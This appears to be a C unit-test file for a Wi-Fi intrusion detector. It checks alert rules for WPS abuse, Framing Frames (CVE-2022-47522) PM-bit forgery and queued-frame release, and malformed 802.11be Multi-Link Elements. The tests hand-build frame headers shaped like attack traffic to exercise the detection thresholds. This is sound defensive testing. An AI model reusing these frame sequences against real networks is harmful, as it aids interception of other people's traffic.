static void test_wps_rules_quiet_on_an_ordinary_bss(void) {
    /* The default answer is silence: an AP advertising WPS with no
     * sessions, no lock transitions and no open walk window is not any
     * of these three findings. */
    wps_begin(1700000000);
    sloth_state_t s; seed_state(&s);
    uint8_t b[6] = {0x74,0xda,0x88,0x09,0x09,0x09};
    add_beacon(&s, "Office", b, "WPA2");
    s.beacon_aps[0].wps_state  = 2;
    s.beacon_aps[0].wps_locked = 1;
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_WPS_PIN_BRUTE), -1);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_WPS_LOCKOUT_CYCLING), -1);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_WPS_PBC_RACE), -1);
    wps_end();
}

/* ── PM-bit forgery — Framing Frames CVE-2022-47522 (#107 shape A) ── */

/* Hand-built STA->AP header: FC + 3 addresses + Sequence Control, plus
 * QoS Control for a QoS subtype. No payload — the rule only reads
 * pm_forge_t, which pm_forge_observe() builds from the header alone. */
static int pmforge_frame(uint8_t *f, int sub, int pm,
                         const uint8_t bssid[6], const uint8_t sta[6],
                         int tid) {
    memset(f, 0, 32);
    f[0] = (uint8_t)((sub << 4) | (2 << 2));
    f[1] = (uint8_t)(0x01 | (pm ? 0x10 : 0));   /* ToDS=1 */
    memcpy(f + 4,  bssid, 6);
    memcpy(f + 10, sta,   6);
    memcpy(f + 16, bssid, 6);
    int len = 24;
    if (sub & 0x08) { f[24] = (uint8_t)(tid & 0x0f); len = 26; }
    return len;
}

static void test_pm_forge_fires_warn_without_ownership(void) {
    alerts_clear(); ownership_clear(); pm_forge_clear(); beacon_clear();
    sloth_state_t s; seed_state(&s);
    static const uint8_t bssid[6] = {0x00,0x11,0x22,0x33,0x44,0x55};
    static const uint8_t sta[6]   = {0x02,0xaa,0x00,0x00,0x00,0x01};
    beacon_record(bssid, "Net", -50, 6, "WPA2", 100, NULL);

    uint8_t f[32]; int len;
    len = pmforge_frame(f, 0xC, 1, bssid, sta, 0);       /* QoS-Null, PM=1 */
    pm_forge_observe(f, len, 1000, 0);
    len = pmforge_frame(f, 0x8, 0, bssid, sta, 5);       /* QoS data, PM=0 */
    pm_forge_observe(f, len, 1000, 50000);               /* 50 ms later */

    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_PM_FORGE);
    ASSERT(i >= 0);
    if (i >= 0) {
        ASSERT_EQ((int)s.alerts[i].sev, (int)ALERT_SEV_WARN);
        ASSERT_STR(s.alerts[i].key, "pmforge:02:aa:00:00:00:01");
        ASSERT(strstr(s.alerts[i].detail, "CVE-2022-47522") != NULL);
        ASSERT(strstr(s.alerts[i].detail, "pattern consistent with") != NULL);
        ASSERT(strstr(s.alerts[i].detail, "YOUR network") == NULL);
        ASSERT_STR(s.alerts[i].technique, "T1557");
    }
    pm_forge_clear(); beacon_clear(); ownership_clear();
}

static void test_pm_forge_escalates_to_crit_on_my_bssid(void) {
    alerts_clear(); ownership_clear(); pm_forge_clear(); beacon_clear();
    sloth_state_t s; seed_state(&s);
    static const uint8_t bssid[6] = {0x00,0x11,0x22,0x33,0x44,0x66};
    static const uint8_t sta[6]   = {0x02,0xbb,0x00,0x00,0x00,0x02};
    beacon_record(bssid, "Net", -50, 6, "WPA2", 100, NULL);
    ASSERT(ownership_add_bssid("00:11:22:33:44:66"));

    uint8_t f[32]; int len;
    len = pmforge_frame(f, 0xC, 1, bssid, sta, 0);
    pm_forge_observe(f, len, 2000, 0);
    len = pmforge_frame(f, 0x8, 0, bssid, sta, 5);
    pm_forge_observe(f, len, 2000, 50000);

    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_PM_FORGE);
    ASSERT(i >= 0);
    if (i >= 0) {
        ASSERT_EQ((int)s.alerts[i].sev, (int)ALERT_SEV_CRIT);
        ASSERT(strstr(s.alerts[i].detail, "YOUR network") != NULL);
    }
    pm_forge_clear(); beacon_clear(); ownership_clear();
}

static void test_pm_forge_quiet_with_no_contradiction(void) {
    alerts_clear(); pm_forge_clear(); beacon_clear();
    sloth_state_t s; seed_state(&s);
    static const uint8_t bssid[6] = {0x00,0x11,0x22,0x33,0x44,0x77};
    static const uint8_t sta[6]   = {0x02,0xcc,0x00,0x00,0x00,0x03};
    beacon_record(bssid, "Net", -50, 6, "WPA2", 100, NULL);

    uint8_t f[32];
    int len = pmforge_frame(f, 0x8, 0, bssid, sta, 5);   /* ordinary PM=0 */
    pm_forge_observe(f, len, 3000, 0);

    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_PM_FORGE), -1);
    pm_forge_clear(); beacon_clear();
}

/* #183 item 2: the contradicting station is the sensor's own radio.
 * Still evaluated (a compromised sensor is worth knowing about), but
 * demoted one step from WARN to LOW and tagged "self" rather than
 * silenced or left reading as a third-party attacker. */
static void test_pm_forge_self_device_demoted_and_tagged(void) {
    alerts_clear(); ownership_clear(); pm_forge_clear(); beacon_clear();
    sloth_state_t s; seed_state(&s);
    static const uint8_t bssid[6] = {0x00,0x11,0x22,0x33,0x44,0x88};
    static const uint8_t sta[6]   = {0x24,0x41,0x8c,0x30,0x97,0xa1};
    beacon_record(bssid, "Net", -50, 6, "WPA2", 100, NULL);
    ASSERT(ownership_self_add(sta));

    uint8_t f[32]; int len;
    len = pmforge_frame(f, 0xC, 1, bssid, sta, 0);
    pm_forge_observe(f, len, 4000, 0);
    len = pmforge_frame(f, 0x8, 0, bssid, sta, 5);
    pm_forge_observe(f, len, 4000, 50000);

    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_PM_FORGE);
    ASSERT(i >= 0);
    if (i >= 0) {
        ASSERT_EQ((int)s.alerts[i].sev, (int)ALERT_SEV_LOW);
        ASSERT(strstr(s.alerts[i].detail, "self") != NULL);
    }
    pm_forge_clear(); beacon_clear(); ownership_clear();
}

/* Same contradiction, but the BSSID is also operator-designated: mine
 * escalates WARN to CRIT, self then demotes one step to WARN — the two
 * effects compose rather than one masking the other. */
static void test_pm_forge_self_device_on_my_bssid_is_warn_not_crit(void) {
    alerts_clear(); ownership_clear(); pm_forge_clear(); beacon_clear();
    sloth_state_t s; seed_state(&s);
    static const uint8_t bssid[6] = {0x00,0x11,0x22,0x33,0x44,0x99};
    static const uint8_t sta[6]   = {0x24,0x41,0x8c,0x30,0x97,0xa2};
    beacon_record(bssid, "Net", -50, 6, "WPA2", 100, NULL);
    ASSERT(ownership_add_bssid("00:11:22:33:44:99"));
    ASSERT(ownership_self_add(sta));

    uint8_t f[32]; int len;
    len = pmforge_frame(f, 0xC, 1, bssid, sta, 0);
    pm_forge_observe(f, len, 5000, 0);
    len = pmforge_frame(f, 0x8, 0, bssid, sta, 5);
    pm_forge_observe(f, len, 5000, 50000);

    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_PM_FORGE);
    ASSERT(i >= 0);
    if (i >= 0) {
        ASSERT_EQ((int)s.alerts[i].sev, (int)ALERT_SEV_WARN);
        ASSERT(strstr(s.alerts[i].detail, "self") != NULL);
        ASSERT(strstr(s.alerts[i].detail, "YOUR network") != NULL);
    }
    pm_forge_clear(); beacon_clear(); ownership_clear();
}

/* The framed station is on the operator's --known-mac roster and the
 * BSSID is designated: the operator's own laptop under a Framing Frames
 * attack on the operator's own network. That is the CRIT the rule is
 * for, so the roster neither demotes it nor tags it "self"; only one of
 * the sensor's own interface addresses does. Seen red (WARN, tagged)
 * with the rule asking ownership_is_own_device(). RECURRING_TRANSIT's
 * roster demotion (#183 ruling 2a) is not extended here either: seen
 * red (WARN, "rostered device") with it copied into rule_pm_forge(). */
static void test_pm_forge_rostered_device_is_not_self(void) {
    alerts_clear(); ownership_clear(); pm_forge_clear(); beacon_clear();
    sloth_state_t s; seed_state(&s);
    static const uint8_t bssid[6] = {0x00,0x11,0x22,0x33,0x44,0xaa};
    static const uint8_t sta[6]   = {0x24,0x41,0x8c,0x30,0x97,0xb1};
    beacon_record(bssid, "Net", -50, 6, "WPA2", 100, NULL);
    ASSERT(ownership_add_bssid("00:11:22:33:44:aa"));
    ASSERT(ownership_add_known_mac("24:41:8c:30:97:b1"));

    uint8_t f[32]; int len;
    len = pmforge_frame(f, 0xC, 1, bssid, sta, 0);
    pm_forge_observe(f, len, 6000, 0);
    len = pmforge_frame(f, 0x8, 0, bssid, sta, 5);
    pm_forge_observe(f, len, 6000, 50000);

    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_PM_FORGE);
    ASSERT(i >= 0);
    if (i >= 0) {
        ASSERT_EQ((int)s.alerts[i].sev, (int)ALERT_SEV_CRIT);
        ASSERT(strstr(s.alerts[i].detail, "self") == NULL);
        ASSERT(strstr(s.alerts[i].detail, "rostered device") == NULL);
        ASSERT(strstr(s.alerts[i].detail, "YOUR network") != NULL);
    }
    pm_forge_clear(); beacon_clear(); ownership_clear();
}

/* ── Queued-frame release — Framing Frames CVE-2022-47522 (#107 shape B) ── */

/* AP -> STA data frame: ToDS=0, FromDS=1, addr1=DA addr2=BSSID
 * addr3=SA (IEEE 802.11-2020 §9.3.2.1 Table 9-26). Payload-free; the
 * rule reads queue_evict_t, which the observer builds from the header
 * alone. */
/* `seq` is the 12-bit Sequence Number at offset 22 (§9.2.4.4). It is a
 * parameter because the threshold counts DISTINCT frames: a retried
 * MSDU repeats its sequence number and must not advance the count. */
static int qevict_downlink_seq(uint8_t *f, const uint8_t bssid[6],
                               const uint8_t sta[6], int seq) {
    memset(f, 0, 32);
    f[0] = (uint8_t)((0x8 << 4) | (2 << 2));   /* QoS data */
    f[1] = 0x02;                               /* FromDS */
    memcpy(f + 4,  sta,   6);
    memcpy(f + 10, bssid, 6);
    memcpy(f + 16, bssid, 6);
    f[22] = (uint8_t)((seq & 0x0f) << 4);
    f[23] = (uint8_t)((seq >> 4) & 0xff);
    return 26;
}

/* The whole queue-evict scenario runs on one synthetic timeline, which
 * it has to now that rule_queue_evict() bounds how recently a release
 * must have happened. alerts_update() reads sloth_wall(), so without
 * this the seeded t=1002 events are decades in the past relative to the
 * rule's clock and nothing fires. The seam exists for exactly this. */
static time_t g_qe_wall;
static time_t qe_wall(void) { return g_qe_wall; }

/* A release recorded at t=1002: a reassociation plus four downlink
 * frames inside the 100 ms window. */
static void qevict_seed_release(const uint8_t bssid[6], const uint8_t sta[6]) {
    queue_evict_note_session_change(bssid, sta, QUEUE_EVICT_SRC_REASSOC,
                                    1002, 0);
    uint8_t f[32];
    for (int i = 0; i < 4; i++) {
        int len = qevict_downlink_seq(f, bssid, sta, 200 + i);
        queue_evict_observe_downlink(f, len, 1002, (long)(10 + i * 10) * 1000);
    }
}

/* A PM-bit contradiction for the same station at t=1000 — two seconds
 * before the release, inside QUEUE_EVICT_CORROB_SECS. Reuses the shape
 * A frame builder above. */
static void qevict_seed_pm_contradiction(const uint8_t bssid[6],
                                         const uint8_t sta[6]) {
    uint8_t f[32]; int len;
    len = pmforge_frame(f, 0xC, 1, bssid, sta, 0);   /* QoS-Null, PM=1 */
    pm_forge_observe(f, len, 1000, 0);
    len = pmforge_frame(f, 0x8, 0, bssid, sta, 5);   /* QoS data,  PM=0 */
    pm_forge_observe(f, len, 1000, 50000);
}

/* A release ages out of the report window (#107).
 *
 * release_count is a LIFETIME figure that only resets in
 * queue_evict_clear(), so without a recency bound one roam fires this
 * key for the rest of the run — and review measured 128 distinct
 * (BSSID,STA) releases filling the whole 128-slot alert engine,
 * evicting every other rule's findings. Same defect class as #105's
 * dedup key, reached from the other direction: there the fan-out was
 * remote-chosen, here it was unbounded in time. */
static void test_queue_evict_ages_out_of_the_report_window(void) {
    alerts_clear(); ownership_clear(); pm_forge_clear(); queue_evict_clear();
    beacon_clear();
    sloth_state_t s; seed_state(&s);
    static const uint8_t bssid[6] = {0x00,0x11,0x22,0x33,0x44,0x77};
    static const uint8_t sta[6]   = {0x02,0xa7,0x00,0x00,0x00,0x07};
    beacon_record(bssid, "Net", -50, 6, "WPA2", 100, NULL);
    qevict_seed_release(bssid, sta);

    /* Just inside the window: still reported. */
    g_qe_wall = 1002 + QUEUE_EVICT_REPORT_SECS;
    sloth_clock_test_set(NULL, qe_wall);
    alerts_update(&s);
    ASSERT(find_alert(&s, ALERT_TYPE_QUEUE_EVICT) >= 0);

    /* One second past it: gone, even though release_count is unchanged.
       That is the whole point — the count is lifetime, the finding is
       not. */
    alerts_clear();
    g_qe_wall = 1002 + QUEUE_EVICT_REPORT_SECS + 1;
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_QUEUE_EVICT), -1);

    alerts_clear(); queue_evict_clear();
    sloth_clock_test_set(NULL, NULL);
}

static void test_queue_evict_warns_when_shape_a_corroborates(void) {
    alerts_clear(); ownership_clear(); pm_forge_clear(); queue_evict_clear();
    beacon_clear();
    g_qe_wall = 1003;                 /* one second after the release */
    sloth_clock_test_set(NULL, qe_wall);
    sloth_state_t s; seed_state(&s);
    static const uint8_t bssid[6] = {0x00,0x11,0x22,0x33,0x44,0x11};
    static const uint8_t sta[6]   = {0x02,0xa1,0x00,0x00,0x00,0x01};
    beacon_record(bssid, "Net", -50, 6, "WPA2", 100, NULL);

    qevict_seed_pm_contradiction(bssid, sta);
    qevict_seed_release(bssid, sta);

    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_QUEUE_EVICT);
    ASSERT(i >= 0);
    if (i >= 0) {
        ASSERT_EQ((int)s.alerts[i].sev, (int)ALERT_SEV_WARN);
        ASSERT_STR(s.alerts[i].key,
                   "qevict:02:a1:00:00:00:01@00:11:22:33:44:11");
        ASSERT_STR(s.alerts[i].technique, "T1557");
        ASSERT_EQ((int)s.alerts[i].confidence, 70);
        /* The detail must name the corroborator, not just assert a
         * severity the operator has to take on trust. */
        ASSERT(strstr(s.alerts[i].detail, "PM_FORGE") != NULL);
        ASSERT(strstr(s.alerts[i].detail, "corroborated by") != NULL);
        ASSERT(strstr(s.alerts[i].detail, "pattern consistent with") != NULL);
        ASSERT(strstr(s.alerts[i].detail, "CVE-2022-47522") != NULL);
        ASSERT(strstr(s.alerts[i].detail, "4 downlink frames") != NULL);
        ASSERT(strstr(s.alerts[i].detail, "reassociation") != NULL);
        ASSERT(strstr(s.alerts[i].detail, "YOUR network") == NULL);
    }
    alerts_clear(); pm_forge_clear(); queue_evict_clear(); beacon_clear();
    sloth_clock_test_set(NULL, NULL);
}

static void test_queue_evict_is_low_and_non_accusatory_uncorroborated(void) {
    alerts_clear(); ownership_clear(); pm_forge_clear(); queue_evict_clear();
    beacon_clear();
    g_qe_wall = 1003;                 /* one second after the release */
    sloth_clock_test_set(NULL, qe_wall);
    sloth_state_t s; seed_state(&s);
    static const uint8_t bssid[6] = {0x00,0x11,0x22,0x33,0x44,0x22};
    static const uint8_t sta[6]   = {0x02,0xa2,0x00,0x00,0x00,0x02};

    /* No PM-bit contradiction on file: this is what an ordinary roam
     * looks like, and it is the common case. */
    qevict_seed_release(bssid, sta);

    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_QUEUE_EVICT);
    ASSERT(i >= 0);
    if (i >= 0) {
        ASSERT_EQ((int)s.alerts[i].sev, (int)ALERT_SEV_LOW);
        ASSERT_EQ((int)s.alerts[i].confidence, 25);
        ASSERT(strstr(s.alerts[i].detail, "uncorroborated") != NULL);
        ASSERT(strstr(s.alerts[i].detail, "ordinary roam") != NULL);
        /* #90's wording discipline: no accusation, and no claim an
         * attack happened. */
        ASSERT(strstr(s.alerts[i].detail, "attack") == NULL);
        ASSERT(strstr(s.alerts[i].detail, "attacker") == NULL);
        ASSERT(strstr(s.alerts[i].detail, "corroborated by") == NULL);
    }
    alerts_clear(); queue_evict_clear();
    sloth_clock_test_set(NULL, NULL);
}

static void test_queue_evict_ownership_alone_does_not_escalate(void) {
    alerts_clear(); ownership_clear(); pm_forge_clear(); queue_evict_clear();
    beacon_clear();
    g_qe_wall = 1003;                 /* one second after the release */
    sloth_clock_test_set(NULL, qe_wall);
    sloth_state_t s; seed_state(&s);
    static const uint8_t bssid[6] = {0x00,0x11,0x22,0x33,0x44,0x33};
    static const uint8_t sta[6]   = {0x02,0xa3,0x00,0x00,0x00,0x03};
    ASSERT(ownership_add_bssid("00:11:22:33:44:33"));

    qevict_seed_release(bssid, sta);

    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_QUEUE_EVICT);
    ASSERT(i >= 0);
    if (i >= 0) {
        /* Deliberately NOT CRIT, unlike PM_FORGE. Clients roam on the
         * operator's own network constantly; promoting every roam to
         * CRIT would bury the type where it matters most. Ownership
         * still shows in the detail. */
        ASSERT_EQ((int)s.alerts[i].sev, (int)ALERT_SEV_LOW);
        ASSERT(strstr(s.alerts[i].detail, "YOUR network") != NULL);
    }
    alerts_clear(); queue_evict_clear(); ownership_clear();
    sloth_clock_test_set(NULL, NULL);
}

static void test_queue_evict_crit_on_my_bssid_with_corroboration(void) {
    alerts_clear(); ownership_clear(); pm_forge_clear(); queue_evict_clear();
    beacon_clear();
    g_qe_wall = 1003;                 /* one second after the release */
    sloth_clock_test_set(NULL, qe_wall);
    sloth_state_t s; seed_state(&s);
    static const uint8_t bssid[6] = {0x00,0x11,0x22,0x33,0x44,0x44};
    static const uint8_t sta[6]   = {0x02,0xa4,0x00,0x00,0x00,0x04};
    beacon_record(bssid, "Net", -50, 6, "WPA2", 100, NULL);
    ASSERT(ownership_add_bssid("00:11:22:33:44:44"));

    qevict_seed_pm_contradiction(bssid, sta);
    qevict_seed_release(bssid, sta);

    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_QUEUE_EVICT);
    ASSERT(i >= 0);
    if (i >= 0) {
        ASSERT_EQ((int)s.alerts[i].sev, (int)ALERT_SEV_CRIT);
        ASSERT(strstr(s.alerts[i].detail, "YOUR network") != NULL);
        ASSERT(strstr(s.alerts[i].detail, "corroborated by") != NULL);
    }
    alerts_clear(); pm_forge_clear(); queue_evict_clear(); beacon_clear();
    ownership_clear();
    sloth_clock_test_set(NULL, NULL);
}

static void test_queue_evict_stale_corroboration_does_not_escalate(void) {
    alerts_clear(); ownership_clear(); pm_forge_clear(); queue_evict_clear();
    beacon_clear();
    g_qe_wall = 1003;                 /* one second after the release */
    sloth_clock_test_set(NULL, qe_wall);
    sloth_state_t s; seed_state(&s);
    static const uint8_t bssid[6] = {0x00,0x11,0x22,0x33,0x44,0x55};
    static const uint8_t sta[6]   = {0x02,0xa5,0x00,0x00,0x00,0x05};
    beacon_record(bssid, "Net", -50, 6, "WPA2", 100, NULL);

    /* Shape A fired for this station, but 60 s before the release —
     * outside QUEUE_EVICT_CORROB_SECS, so it is not evidence about this
     * session. Without this case the corroboration test would pass with
     * the time comparison deleted entirely. */
    uint8_t f[32]; int len;
    len = pmforge_frame(f, 0xC, 1, bssid, sta, 0);
    pm_forge_observe(f, len, 942, 0);
    len = pmforge_frame(f, 0x8, 0, bssid, sta, 5);
    pm_forge_observe(f, len, 942, 50000);
    qevict_seed_release(bssid, sta);

    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_QUEUE_EVICT);
    ASSERT(i >= 0);
    if (i >= 0) {
        ASSERT_EQ((int)s.alerts[i].sev, (int)ALERT_SEV_LOW);
        ASSERT(strstr(s.alerts[i].detail, "uncorroborated") != NULL);
    }
    alerts_clear(); pm_forge_clear(); queue_evict_clear(); beacon_clear();
    sloth_clock_test_set(NULL, NULL);
}

static void test_queue_evict_quiet_below_the_threshold(void) {
    alerts_clear(); ownership_clear(); pm_forge_clear(); queue_evict_clear();
    sloth_state_t s; seed_state(&s);
    static const uint8_t bssid[6] = {0x00,0x11,0x22,0x33,0x44,0x66};
    static const uint8_t sta[6]   = {0x02,0xa6,0x00,0x00,0x00,0x06};

    queue_evict_note_session_change(bssid, sta, QUEUE_EVICT_SRC_ASSOC,
                                    1002, 0);
    uint8_t f[32];
    int len = qevict_downlink_seq(f, bssid, sta, 300);
    queue_evict_observe_downlink(f, len, 1002, 10000);

    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_QUEUE_EVICT), -1);
    alerts_clear(); queue_evict_clear();
}

/* ── MLE invalid link_id — CVE-2026-58374 (#104) ──────────────── */

static void test_mle_invalid_link_id_fires(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    static const uint8_t mld[6] = { 0x02, 0xaa, 0x00, 0x00, 0x00, 0x01 };
    memcpy(s.mlds[0].mld_mac, mld, 6);
    s.mlds[0].malformed_link_id_total = 1;
    s.mlds[0].bad_link_id = 15;
    s.mld_count = 1;

    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_MLE_INVALID_LINK_ID);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
}

static void test_mle_invalid_link_id_quiet_when_clean(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    static const uint8_t mld[6] = { 0x02, 0xaa, 0x00, 0x00, 0x00, 0x02 };
    memcpy(s.mlds[0].mld_mac, mld, 6);
    s.mld_count = 1;   /* malformed_link_id_total left at 0 */

    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_MLE_INVALID_LINK_ID), -1);
}

static void test_mle_invalid_link_id_fires_once_per_mld(void) {
    /* A second, equally-malformed MLD must not collapse into the first
     * incident's key — each MAC is its own finding. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    static const uint8_t mld1[6] = { 0x02, 0xaa, 0x00, 0x00, 0x00, 0x01 };
    static const uint8_t mld2[6] = { 0x02, 0xaa, 0x00, 0x00, 0x00, 0x02 };
    memcpy(s.mlds[0].mld_mac, mld1, 6);
    s.mlds[0].malformed_link_id_total = 1;
    s.mlds[0].bad_link_id = 15;
    memcpy(s.mlds[1].mld_mac, mld2, 6);
    s.mlds[1].malformed_link_id_total = 3;
    s.mlds[1].bad_link_id = 0;   /* a duplicate link_id, not an out-of-range one */
    s.mld_count = 2;

    alerts_update(&s);
    int n = 0;
    for (int i = 0; i < s.alert_count; i++)
        if (s.alerts[i].type == ALERT_TYPE_MLE_INVALID_LINK_ID) n++;
    ASSERT_EQ(n, 2);
}

/* ── MLE Common Info Length mismatch — CVE-2026-58374 class (#104 slice 2) ──── */

static void test_mle_common_info_len_bad_fires(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    static const uint8_t mld[6] = { 0x02, 0xaa, 0x00, 0x00, 0x00, 0x01 };
    memcpy(s.mlds[0].mld_mac, mld, 6);
    s.mlds[0].malformed_common_info_len_total = 1;
    s.mlds[0].bad_common_info_len = 3;
    s.mld_count = 1;

    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_MLE_COMMON_INFO_LEN_BAD);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
}

static void test_mle_common_info_len_bad_quiet_when_clean(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    static const uint8_t mld[6] = { 0x02, 0xaa, 0x00, 0x00, 0x00, 0x02 };
    memcpy(s.mlds[0].mld_mac, mld, 6);
    s.mld_count = 1;   /* malformed_common_info_len_total left at 0 */

    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_MLE_COMMON_INFO_LEN_BAD), -1);
}

static void test_mle_common_info_len_bad_fires_once_per_mld(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    static const uint8_t mld1[6] = { 0x02, 0xaa, 0x00, 0x00, 0x00, 0x01 };
    static const uint8_t mld2[6] = { 0x02, 0xaa, 0x00, 0x00, 0x00, 0x02 };
    memcpy(s.mlds[0].mld_mac, mld1, 6);
    s.mlds[0].malformed_common_info_len_total = 1;
    s.mlds[0].bad_common_info_len = 3;
    memcpy(s.mlds[1].mld_mac, mld2, 6);
    s.mlds[1].malformed_common_info_len_total = 2;
    s.mlds[1].bad_common_info_len = 200;
    s.mld_count = 2;

    alerts_update(&s);
    int n = 0;
    for (int i = 0; i < s.alert_count; i++)
        if (s.alerts[i].type == ALERT_TYPE_MLE_COMMON_INFO_LEN_BAD) n++;
    ASSERT_EQ(n, 2);
}

/* ── MLE subelement bounds overrun — CVE-2026-58374 class (#104 slice 3) ──── */

static void test_mle_subelem_overrun_fires(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    static const uint8_t mld[6] = { 0x02, 0xaa, 0x00, 0x00, 0x00, 0x01 };
    memcpy(s.mlds[0].mld_mac, mld, 6);
    s.mlds[0].malformed_subelem_len_total = 1;
    s.mlds[0].bad_subelem_len = 10;
    s.mlds[0].subelem_overrun_bytes = 1;
    s.mld_count = 1;

    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_MLE_SUBELEM_OVERRUN);
    ASSERT(idx >= 0);
    /* CRIT, not the WARN its two sibling MLE rules use: this is the
     * overrun itself, not a length shaped to cause one. */
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
}

static void test_mle_subelem_overrun_quiet_when_clean(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    static const uint8_t mld[6] = { 0x02, 0xaa, 0x00, 0x00, 0x00, 0x02 };
    memcpy(s.mlds[0].mld_mac, mld, 6);
    s.mld_count = 1;   /* malformed_subelem_len_total left at 0 */

    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_MLE_SUBELEM_OVERRUN), -1);
}

static void test_mle_subelem_overrun_fires_once_per_mld(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    static const uint8_t mld1[6] = { 0x02, 0xaa, 0x00, 0x00, 0x00, 0x01 };
    static const uint8_t mld2[6] = { 0x02, 0xaa, 0x00, 0x00, 0x00, 0x02 };
    memcpy(s.mlds[0].mld_mac, mld1, 6);
    s.mlds[0].malformed_subelem_len_total = 1;
    s.mlds[0].subelem_overrun_bytes = 1;
    memcpy(s.mlds[1].mld_mac, mld2, 6);
    s.mlds[1].malformed_subelem_len_total = 4;
    s.mlds[1].bad_subelem_len = 200;
    s.mlds[1].subelem_overrun_bytes = 191;
    s.mld_count = 2;

    alerts_update(&s);
    int n = 0;
    for (int i = 0; i < s.alert_count; i++)
        if (s.alerts[i].type == ALERT_TYPE_MLE_SUBELEM_OVERRUN) n++;
    ASSERT_EQ(n, 2);
}

/* ── MLD MAC collision — IEEE 802.11be 9.4.2.312 (#104 slice 4) ──── */

static void test_mld_mac_collision_fires(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    static const uint8_t mld[6] = { 0x02, 0xaa, 0x00, 0x00, 0x00, 0x01 };
    static const uint8_t coll[6] = { 0x02, 0xaa, 0x00, 0x00, 0x00, 0x22 };
    memcpy(s.mlds[0].mld_mac, mld, 6);
    s.mlds[0].mac_collision_total = 1;
    s.mlds[0].collision_link_id = 0;
    memcpy(s.mlds[0].collision_mac, coll, 6);
    s.mld_count = 1;

    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_MLD_MAC_COLLISION);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
}

static void test_mld_mac_collision_quiet_when_clean(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    static const uint8_t mld[6] = { 0x02, 0xaa, 0x00, 0x00, 0x00, 0x02 };
    memcpy(s.mlds[0].mld_mac, mld, 6);
    s.mld_count = 1;   /* mac_collision_total left at 0 */

    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_MLD_MAC_COLLISION), -1);
}

static void test_mld_mac_collision_fires_once_per_mld(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    static const uint8_t mld1[6] = { 0x02, 0xaa, 0x00, 0x00, 0x00, 0x01 };
    static const uint8_t mld2[6] = { 0x02, 0xaa, 0x00, 0x00, 0x00, 0x02 };
    static const uint8_t coll[6] = { 0x02, 0xaa, 0x00, 0x00, 0x00, 0x33 };
    memcpy(s.mlds[0].mld_mac, mld1, 6);
    s.mlds[0].mac_collision_total = 1;
    memcpy(s.mlds[0].collision_mac, coll, 6);
    memcpy(s.mlds[1].mld_mac, mld2, 6);
    s.mlds[1].mac_collision_total = 2;
    memcpy(s.mlds[1].collision_mac, coll, 6);
    s.mld_count = 2;

    alerts_update(&s);
    int n = 0;
    for (int i = 0; i < s.alert_count; i++)
        if (s.alerts[i].type == ALERT_TYPE_MLD_MAC_COLLISION) n++;
    ASSERT_EQ(n, 2);
}

/* ── MLE cross-link cipher/PMF downgrade (#104 slice 5) ─────────── */

static void test_mle_cross_link_cipher_downgrade_fires(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    static const uint8_t mld[6] = { 0x02, 0xaa, 0x00, 0x00, 0x00, 0x01 };
    memcpy(s.mlds[0].mld_mac, mld, 6);
    s.mlds[0].cross_link_cipher_downgrade_total = 1;
    s.mlds[0].downgrade_link_id = 1;
    s.mlds[0].downgrade_peer_link_id = 0;
    s.mlds[0].downgrade_cipher_mismatch = 1;
    s.mld_count = 1;

    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_MLE_CROSS_LINK_CIPHER_DOWNGRADE);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
}

static void test_mle_cross_link_cipher_downgrade_quiet_when_clean(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    static const uint8_t mld[6] = { 0x02, 0xaa, 0x00, 0x00, 0x00, 0x02 };
    memcpy(s.mlds[0].mld_mac, mld, 6);
    s.mld_count = 1;   /* cross_link_cipher_downgrade_total left at 0 */

    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_MLE_CROSS_LINK_CIPHER_DOWNGRADE), -1);
}

